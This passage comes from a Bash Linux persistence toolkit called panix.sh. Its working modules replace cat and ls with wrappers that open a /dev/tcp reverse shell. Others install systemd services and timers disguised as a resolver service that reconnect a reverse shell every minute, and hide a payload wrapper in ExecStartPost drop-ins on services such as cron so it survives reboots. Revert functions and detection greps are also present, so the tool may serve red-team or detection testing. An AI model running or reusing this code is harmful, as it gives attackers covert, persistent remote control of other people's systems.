	# Function to revert SUID for default binaries
	revert_default_suid() {
		echo "[+] Reverting SUID bits on default binaries..."

		for bin in "${default_binaries[@]}"; do
			if command -v "$bin" &> /dev/null; then
				bin_path=$(command -v "$bin")
				# Resolve symbolic links to get the real path
				real_bin_path=$(realpath "$bin_path")
				remove_suid_bit "$real_bin_path"
			else
				echo "[-] Binary '$bin' not found on the system. Skipping."
			fi
		done
	}

	# Revert default SUID bits
	revert_default_suid

	return 0
}

# Module: setup_system_binary_backdoor.sh
setup_system_binary_backdoor() {
	local default=0
	local custom=0
	local warning=0
	local ip=""
	local port=""
	local binary=""
	local command=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_system_binary_backdoor() {
		echo "Usage: ./panix.sh --system-binary [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default system binary backdoor settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom system binary backdoor settings"
		echo "  --binary <binary>            Specify the binary to backdoor"
		echo "  --command <command>          Specify the custom command to execute"
		echo "  --warning                    This may interrupt your system.. Be careful!"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--warning )
				warning=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--binary )
				shift
				binary=$1
				;;
			--command )
				shift
				command=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --system-binary --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --system-binary --custom --binary \"/bin/cat\" --command \"/bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337'\" --warning"
				exit 0
				;;
			--help|-h)
				usage_system_binary_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --system-binary-backdoor: $1"
				echo "Try './panix.sh --system-binary --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --system-binary --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --system-binary --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --system-binary --help' for more information."
			exit 1
		fi

		local binaries=("cat" "ls")

		for bin in "${binaries[@]}"; do
			if command -v $bin &> /dev/null; then
				local path=$(command -v $bin)
				mv $path $path.original
				echo -e '#!/bin/bash\n/bin/bash -c "bash -i >& /dev/tcp/'$ip'/'$port' 0>&1 2>/dev/null &"\n'$path'.original "$@"' > $path
				chmod +x $path
				echo "[+] $bin backdoored successfully."
			else
				echo "[-] $bin is not present on the system."
			fi
		done

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $binary || -z $command ]]; then
			echo "Error: --binary and --command must be specified when using --custom."
			echo "Try './panix.sh --system-binary --help' for more information."
			exit 1
		fi

		if [[ $warning -eq 0 ]]; then
			echo "Error: --warning must be specified when using --custom."
			echo "Warning: this will overwrite the original binary with the backdoored version."
			echo "You better know what you are doing with that custom command!"
			echo "Try './panix.sh --system-binary --help' for more information."
			exit 1
		fi

		if command -v $binary &> /dev/null; then
			local path=$(command -v $binary)
			mv $path $path.original
			echo -e '#!/bin/bash\n'$command' 2>/dev/null\n'$path'.original "$@"' > $path
			chmod +x $path
			echo "[+] $binary backdoored successfully."
		else
			echo "[-] $binary is not present on the system."
		fi
	fi
}

# Revert Module: revert_system_binary_backdoor.sh
revert_system_binary() {
	usage_revert_system_binary() {
		echo "Usage: ./panix.sh --revert system-binary"
		echo "Reverts any changes made by the setup_system_binary_backdoor module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Default binaries used in the setup function
	local default_binaries=("cat" "ls")

	# Function to restore a binary
	restore_binary() {
		local binary_name="$1"
		local binary_path
		binary_path=$(command -v "$binary_name" 2>/dev/null)

		if [[ -z "$binary_path" ]]; then
			echo "[-] Binary '$binary_name' not found in PATH."
			return
		fi

		if [[ -f "${binary_path}.original" ]]; then
			echo "[+] Restoring original binary for '$binary_name'..."
			mv -f "${binary_path}.original" "$binary_path"
			chmod +x "$binary_path"
			echo "[+] '$binary_name' restored successfully."
		else
			echo "[-] Backup for '$binary_name' not found. Skipping."
		fi
	}

	# Restore default binaries
	for bin in "${default_binaries[@]}"; do
		restore_binary "$bin"
	done

	# Check for any custom backdoored binaries
	# This assumes that any binary with a '.original' backup was backdoored
	echo "[+] Searching for custom backdoored binaries..."
	find / -type f -name "*.original" 2>/dev/null | while read -r backup_file; do
		original_file="${backup_file%.original}"
		if [[ -f "$original_file" ]]; then
			echo "[+] Restoring custom binary '$original_file'..."
			mv -f "$backup_file" "$original_file"
			chmod +x "$original_file"
			echo "[+] '$original_file' restored successfully."
		fi
	done

	return 0
}

# Module: setup_systemd.sh
setup_systemd() {
	local service_path=""
	local timer_path=""
	local timer=0
	local command=""
	local custom=0
	local default=0
	local ip=""
	local port=""

	usage_systemd() {
		echo "Usage: ./panix.sh --systemd [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default systemd settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom systemd settings (make sure they are valid!)"
		echo "  --path <path>                Specify custom service path (must end with .service)"
		echo "  --command <command>          Specify custom persistence command (no validation)"
		echo "  --timer                      Create systemd timer (1 minute interval)"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--path )
				shift
				service_path=$1
				if [[ ! $service_path == *.service ]]; then
					echo "Error: --path must end with .service"
					exit 1
				fi
				;;
			--command )
				shift
				command=$1
				;;
			--timer )
				timer=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --systemd --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --systemd --custom --command \"/bin/bash -c 'sh -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --path \"/usr/local/lib/systemd/system/evil.service\" --timer"
				exit 0
				;;
			--help|-h)
				usage_systemd
				exit 0
				;;
			* )
				echo "Invalid option for --systemd: $1"
				echo "Try './panix.sh --systemd --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --systemd --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --systemd --help' for more information."
			exit 1
		fi

		if check_root; then
			service_path="/usr/local/lib/systemd/system/dbus-org.freedesktop.resolved.service"
			timer_path="/usr/local/lib/systemd/system/dbus-org.freedesktop.resolved.timer"
		else
			local current_user=$(whoami)
			service_path="/home/$current_user/.config/systemd/user/dbus-org.freedesktop.resolved.service"
			timer_path="/home/$current_user/.config/systemd/user/dbus-org.freedesktop.resolved.timer"
		fi

		mkdir -p $(dirname "$service_path")
		cat <<-EOF > $service_path
		[Unit]
		Description=Network Name Resolution

		[Service]
		ExecStart=/usr/bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'
		Restart=always
		RestartSec=60

		[Install]
		WantedBy=default.target
		EOF

		if check_root; then
		if [ -f /usr/local/lib/systemd/system/dbus-org.freedesktop.resolved.service ]; then
			echo "Service file created successfully!"
		else
			echo "Failed to create service file!"
			exit 1
		fi

		else
			if [ -f /home/$current_user/.config/systemd/user/dbus-org.freedesktop.resolved.service ]; then
				echo "Service file created successfully!"
			else
				echo "Failed to create service file!"
				exit 1
			fi
		fi

		cat <<-EOF > $timer_path
		[Unit]
		Description=Network Name Resolution Timer

		[Timer]
		OnCalendar=*:*:00
		Persistent=true

		[Install]
		WantedBy=timers.target
		EOF

				if check_root; then
			if [ -f /usr/local/lib/systemd/system/dbus-org.freedesktop.resolved.timer ]; then
				echo "Timer file created successfully!"
			else
				echo "Failed to create timer file!"
				exit 1
			fi

		else
			if [ -f /home/$current_user/.config/systemd/user/dbus-org.freedesktop.resolved.timer ]; then
				echo "Timer file created successfully!"
			else
				echo "Failed to create timer file!"
				exit 1
			fi
		fi

		if check_root; then
			systemctl daemon-reload
			systemctl enable $(basename $timer_path)
			systemctl start $(basename $timer_path)
		else
			systemctl --user daemon-reload
			systemctl --user enable $(basename $timer_path)
			systemctl --user start $(basename $timer_path)
		fi

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $service_path || -z $command ]]; then
			echo "Error: --path and --command must be specified when using --custom."
			echo "Try './panix.sh --systemd --help' for more information."
			exit 1
		fi

		mkdir -p $(dirname "$service_path")
		cat <<-EOF > $service_path
		[Unit]
		Description=Custom Service

		[Service]
		ExecStart=$command
		Restart=always
		RestartSec=60

		[Install]
		WantedBy=default.target
		EOF

		if [ -f $service_path ]; then
			echo "Service file created successfully!"
		else
			echo "Failed to create service file!"
			exit 1
		fi

		if check_root; then
			systemctl daemon-reload
			systemctl enable $(basename $service_path)
			systemctl start $(basename $service_path)
		else
			systemctl --user daemon-reload
			systemctl --user enable $(basename $service_path)
			systemctl --user start $(basename $service_path)
		fi

		if [[ $timer -eq 1 ]]; then
			timer_path="${service_path%.service}.timer"
			mkdir -p $(dirname "$timer_path")
			cat <<-EOF > $timer_path
			[Unit]
			Description=Custom Timer

			[Timer]
			OnCalendar=*:*:00
			Persistent=true

			[Install]
			WantedBy=timers.target
			EOF

			if [ -f $timer_path ]; then
				echo "Timer file created successfully!"
			else
				echo "Failed to create timer file!"
				exit 1
			fi

			if check_root; then
				systemctl daemon-reload
				systemctl enable $(basename $timer_path)
				systemctl start $(basename $timer_path)
			else
				systemctl --user daemon-reload
				systemctl --user enable $(basename $timer_path)
				systemctl --user start $(basename $timer_path)
			fi
		fi
	else
		echo "Error: Either --default or --custom must be specified for --systemd."
		echo "Try './panix.sh --systemd --help' for more information."
		exit 1
	fi

	echo "[+] Systemd service persistence established!"
}

# Revert Module: revert_systemd.sh
revert_systemd() {
    usage_revert_systemd() {
        echo "Usage: ./panix.sh --revert systemd"
        echo "Reverts any changes made by the setup_systemd module."
    }

    if ! check_root; then
        echo "Error: This function can only be run as root."
        return 1
    fi

    # Revert default services
    default_service_name="dbus-org.freedesktop.resolved.service"
    default_timer_name="dbus-org.freedesktop.resolved.timer"
    default_system_service_path="/usr/local/lib/systemd/system/$default_service_name"
    default_system_timer_path="/usr/local/lib/systemd/system/$default_timer_name"

    # Disable and stop the default system-level timer and service
    if [[ -f "$default_system_service_path" || -f "$default_system_timer_path" ]]; then
        echo "[+] Disabling and stopping default system-level systemd services..."

        systemctl stop "$default_timer_name" 2>/dev/null
        systemctl disable "$default_timer_name" 2>/dev/null

        systemctl stop "$default_service_name" 2>/dev/null
        systemctl disable "$default_service_name" 2>/dev/null

        # Remove the service and timer files
        rm -f "$default_system_service_path" "$default_system_timer_path"

        echo "[+] Removed default system-level systemd service and timer files."
    else
        echo "[-] Default system-level systemd service and timer files not found."
    fi

    # Revert default user-level services
    for user_home in /home/*; do
        if [ -d "$user_home/.config/systemd/user" ]; then
            user_service_path="$user_home/.config/systemd/user/$default_service_name"
            user_timer_path="$user_home/.config/systemd/user/$default_timer_name"
            user_name=$(basename "$user_home")

            if [[ -f "$user_service_path" || -f "$user_timer_path" ]]; then
                echo "[+] Disabling and stopping default user-level systemd services for user '$user_name'..."

                su - "$user_name" -c "systemctl --user stop '$default_timer_name'" 2>/dev/null
                su - "$user_name" -c "systemctl --user disable '$default_timer_name'" 2>/dev/null

                su - "$user_name" -c "systemctl --user stop '$default_service_name'" 2>/dev/null
                su - "$user_name" -c "systemctl --user disable '$default_service_name'" 2>/dev/null

                # Remove the service and timer files
                rm -f "$user_service_path" "$user_timer_path"

                echo "[+] Removed default user-level systemd service and timer files for user '$user_name'."
            else
                echo "[-] Default user-level systemd service and timer files not found for user '$user_name'."
            fi
        fi
    done

    # Reload systemd daemon
    systemctl daemon-reload

    # For each user, reload the user systemd daemon
    for user_home in /home/*; do
        if [ -d "$user_home/.config/systemd/user" ]; then
            user_name=$(basename "$user_home")
            su - "$user_name" -c "systemctl --user daemon-reload" 2>/dev/null
        fi
    done

    # Attempt to detect and remove custom malicious services
    echo "[+] Searching for custom malicious systemd services..."

    # Define directories to search for malicious services
    service_dirs=(
        "/usr/local/lib/systemd/system"
        "/etc/systemd/system"
    )

    # Search for suspicious system-level services
    for dir in "${service_dirs[@]}"; do
        if [ -d "$dir" ]; then
            find "$dir" -type f -name "*.service" -o -name "*.timer" 2>/dev/null | while read -r service_file; do
                # Check if the service file contains suspicious commands
                if grep -Eq "(bash -i >& /dev/tcp|ExecStart=.*bash -c)" "$service_file"; then
                    service_name=$(basename "$service_file")
                    echo "[+] Found suspicious system-level service: '$service_name'"

                    # Disable and stop the service
                    systemctl stop "$service_name" 2>/dev/null
                    systemctl disable "$service_name" 2>/dev/null

                    # Remove the service file
                    rm -f "$service_file"

                    echo "[+] Removed suspicious system-level service: '$service_name'"
                fi
            done
        fi
    done

    # Search for suspicious user-level services
    for user_home in /home/*; do
        if [ -d "$user_home/.config/systemd/user" ]; then
            user_name=$(basename "$user_home")
            find "$user_home/.config/systemd/user/" -type f -name "*.service" -o -name "*.timer" 2>/dev/null | while read -r service_file; do
                if grep -Eq "(bash -i >& /dev/tcp|ExecStart=.*bash -c)" "$service_file"; then
                    service_name=$(basename "$service_file")
                    echo "[+] Found suspicious user-level service for user '$user_name': '$service_name'"

                    # Disable and stop the service
                    su - "$user_name" -c "systemctl --user stop '$service_name'" 2>/dev/null
                    su - "$user_name" -c "systemctl --user disable '$service_name'" 2>/dev/null

                    # Remove the service file
                    rm -f "$service_file"

                    echo "[+] Removed suspicious user-level service for user '$user_name': '$service_name'"
                fi
            done
        fi
    done

    # Reload daemons again
    systemctl daemon-reload

    for user_home in /home/*; do
        if [ -d "$user_home/.config/systemd/user" ]; then
            user_name=$(basename "$user_home")
            su - "$user_name" -c "systemctl --user daemon-reload" 2>/dev/null
        fi
    done

    return 0
}

# Module: setup_systemd_dropin.sh
setup_systemd_dropin() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_service=""

	# Systemd .conf drop-in override persistence.
	#
	# Abuses systemd's override mechanism to inject an ExecStartPost=
	# directive into an existing service. The payload fires every time
	# the service (re)starts — including at boot — without modifying
	# the original unit file.
	#
	# Root path:  /etc/systemd/system/<service>.service.d/override.conf
	# User path:  ~/.config/systemd/user/<service>.service.d/override.conf
	#
	# Ref: https://www.freedesktop.org/software/systemd/man/latest/systemd-system.conf.html

	usage_systemd_dropin() {
		echo "Usage: ./panix.sh --systemd-dropin [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --service <name>                   Target service to parasitize (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --service <name>                   Target service to parasitize (required for --custom)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--service )
				shift
				target_service="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (as root — parasitizes a system service):"
				echo "sudo ./panix.sh --systemd-dropin --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (as root — target specific service):"
				echo "sudo ./panix.sh --systemd-dropin --default --ip 10.10.10.10 --port 1337 --service cron"
				echo ""
				echo "--default (as user — parasitizes a user service):"
				echo "./panix.sh --systemd-dropin --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --systemd-dropin --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" &' --service ssh"
				exit 0
				;;
			--help|-h )
				usage_systemd_dropin
				exit 0
				;;
			* )
				echo "Invalid option for --systemd-dropin: $1"
				echo "Try './panix.sh --systemd-dropin --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --systemd-dropin --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --systemd-dropin --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --systemd-dropin --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --systemd-dropin --help' for more information."
			exit 1
		fi
		if [[ -z $target_service ]]; then
			echo "Error: --service must be specified when using --custom."
			echo "Try './panix.sh --systemd-dropin --help' for more information."
			exit 1
		fi
	fi

	# ================================================================
	# Auto-detect a suitable target service
	# ================================================================
	# Pick a commonly-running service to parasitize. The payload runs
	# via ExecStartPost= so the real service functions normally.
	#
	# Requirements for a good target:
	#   1. The service must be ENABLED (starts at boot / login)
	#   2. The service must NOT be socket-activated — on Ubuntu 24.04+,
	#      ssh uses ssh.socket, meaning ssh.service never starts on its
	#      own at boot. A drop-in on ssh.service would only fire on
	#      manual restart, not on reboot.
	#   3. The service should be present across most distributions.

	# Helper: check if a service is socket-activated (has a matching .socket unit)
	is_socket_activated() {
		local svc="$1"
		systemctl cat "${svc}.socket" &>/dev/null && \
			systemctl is-enabled "${svc}.socket" &>/dev/null
	}

	if [[ -z "$target_service" ]]; then
		if check_root; then
			# System services — ordered by reliability for boot persistence.
			# ssh/sshd are deprioritized because modern distros use socket
			# activation (ssh.socket) which bypasses ssh.service at boot.
			local candidates=(
				"cron"
				"crond"
				"rsyslog"
				"NetworkManager"
				"systemd-logind"
				"systemd-journald"
				"dbus"
				"polkit"
				"ssh"
				"sshd"
			)

			for candidate in "${candidates[@]}"; do
				# Must be enabled (starts at boot)
				if ! systemctl is-enabled "${candidate}.service" &>/dev/null; then
					continue
				fi
				# Skip socket-activated services — the .service unit
				# won't start on its own at boot
				if is_socket_activated "$candidate"; then
					echo "[*] Skipping ${candidate}.service (socket-activated, won't start at boot)."
					continue
				fi
				# Verify it's actually running
				if systemctl is-active "${candidate}.service" &>/dev/null; then
					target_service="$candidate"
					break
				fi
			done
		else
			# User services — pick from common user session services.
			# These start when the user session begins (graphical login).
			local candidates=(
				"pipewire"
				"pulseaudio"
				"dbus"
				"gpg-agent"
				"at-spi-dbus-bus"
			)

			for candidate in "${candidates[@]}"; do
				if systemctl --user is-active "${candidate}.service" &>/dev/null; then
					target_service="$candidate"
					break
				fi
			done
		fi

		if [[ -z "$target_service" ]]; then
			echo "[-] Error: Could not auto-detect a suitable running service."
			echo "    Specify a target with --service <name>."
			exit 1
		fi

		echo "[*] Auto-detected target service: ${target_service}.service"
	else
		# Validate user-specified service exists
		if check_root; then
			if ! systemctl cat "${target_service}.service" &>/dev/null; then
				echo "[-] Warning: '${target_service}.service' does not appear to be a known system service."
				echo "    Proceeding anyway — the drop-in will take effect if the service is installed later."
			fi
			# Warn about socket-activated services
			if is_socket_activated "$target_service"; then
				echo "[!] Warning: '${target_service}.service' appears to be socket-activated."
				echo "[!] The drop-in may NOT fire on boot (only on manual restart)."
				echo "[!] Consider using a non-socket-activated service like 'cron' instead."
			fi
		else
			if ! systemctl --user cat "${target_service}.service" &>/dev/null; then
				echo "[-] Warning: '${target_service}.service' does not appear to be a known user service."
				echo "    Proceeding anyway — the drop-in will take effect if the service is installed later."
			fi
		fi
		echo "[*] Target service: ${target_service}.service"
	fi

	# ================================================================
	# Deploy the drop-in override
	# ================================================================
	# We use a wrapper script instead of inlining the payload in
	# ExecStartPost=. This avoids:
	#   1. Nested quoting issues (systemd's exec parser breaks on
	#      single quotes inside single-quoted /bin/sh -c '...' args)
	#   2. Boot timing — the wrapper includes a small delay so the
	#      network is up before the reverse shell connects.
	#
	# The drop-in override .conf points ExecStartPost= at the wrapper.

	local dropin_dir=""
	local dropin_conf=""
	local wrapper_script=""

	if check_root; then
		dropin_dir="/etc/systemd/system/${target_service}.service.d"
		dropin_conf="${dropin_dir}/override.conf"
		wrapper_script="/usr/local/lib/.panix-dropin.sh"
	else
		dropin_dir="${HOME}/.config/systemd/user/${target_service}.service.d"
		dropin_conf="${dropin_dir}/override.conf"
		wrapper_script="${HOME}/.local/lib/.panix-dropin.sh"
	fi

	mkdir -p "$dropin_dir"
	mkdir -p "$(dirname "$wrapper_script")"

	# Create the wrapper script.
	# The sleep gives the network stack time to initialise on boot.
	printf '#!/bin/sh\n# PANIX\nsleep 10\n%s\n' "$payload" > "$wrapper_script"
	chmod 0755 "$wrapper_script"
	echo "[+] Created wrapper script: $wrapper_script"

	# Write the drop-in override
	printf '# PANIX\n[Service]\nExecStartPost=%s\n' "$wrapper_script" > "$dropin_conf"

	if [[ ! -f "$dropin_conf" ]]; then
		echo "[-] Error: Failed to create drop-in override at $dropin_conf."
		exit 1
	fi

	chmod 0644 "$dropin_conf"
	echo "[+] Created drop-in override: $dropin_conf"

	# Fix ownership when running as root for non-root users' user services
	if check_root && [[ "$dropin_dir" == /home/* ]]; then
		local home_dir
		home_dir=$(echo "$dropin_dir" | grep -oP '^/home/[^/]+')
		local owner
		owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
		if [[ -n "$owner" ]]; then
			chown -R "$owner" "${home_dir}/.config/systemd"
			chown "$owner" "$wrapper_script"
			chown "$owner" "$(dirname "$wrapper_script")"
		fi
	fi

	# Reload the daemon so systemd picks up the new drop-in
	if check_root; then
		systemctl daemon-reload
		echo "[+] Reloaded systemd daemon."
	else
		systemctl --user daemon-reload
		echo "[+] Reloaded user systemd daemon."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Systemd drop-in persistence established!"
	echo "[*] Drop-in:  $dropin_conf"
	echo "[*] Wrapper:  $wrapper_script"
	echo "[*] Payload fires via ExecStartPost= every time ${target_service}.service starts."
	if check_root; then
		echo "[*] To trigger immediately: sudo systemctl restart ${target_service}.service"
	else
		echo "[*] To trigger immediately: systemctl --user restart ${target_service}.service"
	fi
	echo "[*] Persistence survives reboots — the drop-in loads automatically."
}

# Revert Module: revert_systemd_dropin.sh
revert_systemd_dropin() {
	usage_revert_systemd_dropin() {
		echo "Usage: ./panix.sh --revert systemd-dropin"
		echo "Reverts any changes made by the setup_systemd_dropin module."
	}

	local found=0

	# ================================================================
	# Step 1: Remove PANIX drop-in overrides from system services
	# ================================================================
	# System drop-ins live in /etc/systemd/system/<service>.service.d/
	# We look for .conf files containing "# PANIX".

	if check_root; then
		local system_dropin_base="/etc/systemd/system"
		local system_daemon_reload=0

		for dropin_dir in "${system_dropin_base}"/*.service.d; do
			if [[ -d "$dropin_dir" ]]; then
				for conf_file in "${dropin_dir}"/*.conf; do
					if [[ -f "$conf_file" ]] && grep -q "# PANIX" "$conf_file" 2>/dev/null; then
						rm -f "$conf_file"
						echo "[+] Removed drop-in override: $conf_file"
						found=1
						system_daemon_reload=1

						# Remove the .service.d directory if now empty
						if [[ -z "$(ls -A "$dropin_dir" 2>/dev/null)" ]]; then
							rmdir "$dropin_dir" 2>/dev/null
							echo "[+] Removed empty drop-in directory: $dropin_dir"
						fi
					fi
				done
			fi
		done

		# Remove system-level wrapper script
		local system_wrapper="/usr/local/lib/.panix-dropin.sh"
		if [[ -f "$system_wrapper" ]] && grep -q "# PANIX" "$system_wrapper" 2>/dev/null; then
			rm -f "$system_wrapper"
			echo "[+] Removed wrapper script: $system_wrapper"
			found=1
		fi

		if [[ $system_daemon_reload -eq 1 ]]; then
			systemctl daemon-reload
			echo "[+] Reloaded systemd daemon."
		fi
	fi

	# ================================================================
	# Step 2: Remove PANIX drop-in overrides from user services
	# ================================================================
	# User drop-ins live in ~/.config/systemd/user/<service>.service.d/

	revert_user_dropins() {
		local home_dir="$1"
		local user_dropin_base="${home_dir}/.config/systemd/user"
		local user_daemon_reload=0

		if [[ ! -d "$user_dropin_base" ]]; then
			# Still check for orphaned wrapper script
			local user_wrapper="${home_dir}/.local/lib/.panix-dropin.sh"
			if [[ -f "$user_wrapper" ]] && grep -q "# PANIX" "$user_wrapper" 2>/dev/null; then
				rm -f "$user_wrapper"
				echo "[+] Removed wrapper script: $user_wrapper"
				found=1
			fi
			return
		fi

		for dropin_dir in "${user_dropin_base}"/*.service.d; do
			if [[ -d "$dropin_dir" ]]; then
				for conf_file in "${dropin_dir}"/*.conf; do
					if [[ -f "$conf_file" ]] && grep -q "# PANIX" "$conf_file" 2>/dev/null; then
						rm -f "$conf_file"
						echo "[+] Removed drop-in override: $conf_file"
						found=1
						user_daemon_reload=1

						# Remove the .service.d directory if now empty
						if [[ -z "$(ls -A "$dropin_dir" 2>/dev/null)" ]]; then
							rmdir "$dropin_dir" 2>/dev/null
							echo "[+] Removed empty drop-in directory: $dropin_dir"
						fi
					fi
				done
			fi
		done

		# Remove user-level wrapper script
		local user_wrapper="${home_dir}/.local/lib/.panix-dropin.sh"
		if [[ -f "$user_wrapper" ]] && grep -q "# PANIX" "$user_wrapper" 2>/dev/null; then
			rm -f "$user_wrapper"
			echo "[+] Removed wrapper script: $user_wrapper"
			found=1
		fi

		if [[ $user_daemon_reload -eq 1 ]]; then
			# Try to reload the user daemon
			local username
			username=$(basename "$home_dir")
			if check_root; then
				# When running as root, use su to reload the user daemon
				su - "$username" -c "systemctl --user daemon-reload" 2>/dev/null
			else
				systemctl --user daemon-reload 2>/dev/null
			fi
			echo "[+] Reloaded user systemd daemon for: $home_dir"
		fi
	}

	if check_root; then
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				revert_user_dropins "$user_home"
			fi
		done
		revert_user_dropins "/root"
	else
		revert_user_dropins "$HOME"
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX systemd drop-in persistence artifacts found."
	else
		echo "[+] Systemd drop-in persistence reverted."
	fi

	return 0
}

# Module: setup_tmpfiles.sh
setup_tmpfiles() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Reference: systemd-tmpfiles(8), tmpfiles.d(5)
	#
	# systemd-tmpfiles manages temporary and volatile files/directories.
	# It reads configuration from /etc/tmpfiles.d/, /usr/lib/tmpfiles.d/,
	# and /run/tmpfiles.d/ at boot (via systemd-tmpfiles-setup.service).
	#
	# This module abuses tmpfiles.d as a PERSISTENCE ENABLER:
	# 1. Stores a payload in a hidden location (/usr/local/lib/.panix/)
	# 2. Creates a tmpfiles.d config that uses the C (copy) type to
	#    recreate the payload at /etc/profile.d/ on every boot
	# 3. If an admin deletes the profile.d script, systemd-tmpfiles
	#    automatically recreates it on next boot from the hidden source
	#
	# This is NOT a standalone persistence technique — execution depends
	# on shell profile sourcing at user login. The tmpfiles.d config acts
	# as a self-healing mechanism for the persistence artifact.
	#
	# tmpfiles.d type reference:
	#   C  = Copy file (only if destination doesn't exist)
	#   f  = Create file with inline content (only if doesn't exist)
	#   f+ = Create or overwrite file with inline content

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_tmpfiles() {
		echo "Usage: ./panix.sh --tmpfiles [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --tmpfiles --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --tmpfiles --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_tmpfiles
				exit 0
				;;
			* )
				echo "Invalid option for --tmpfiles: $1"
				echo "Try './panix.sh --tmpfiles --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --tmpfiles --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --tmpfiles --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --tmpfiles --help' for more information."
			exit 1
		fi
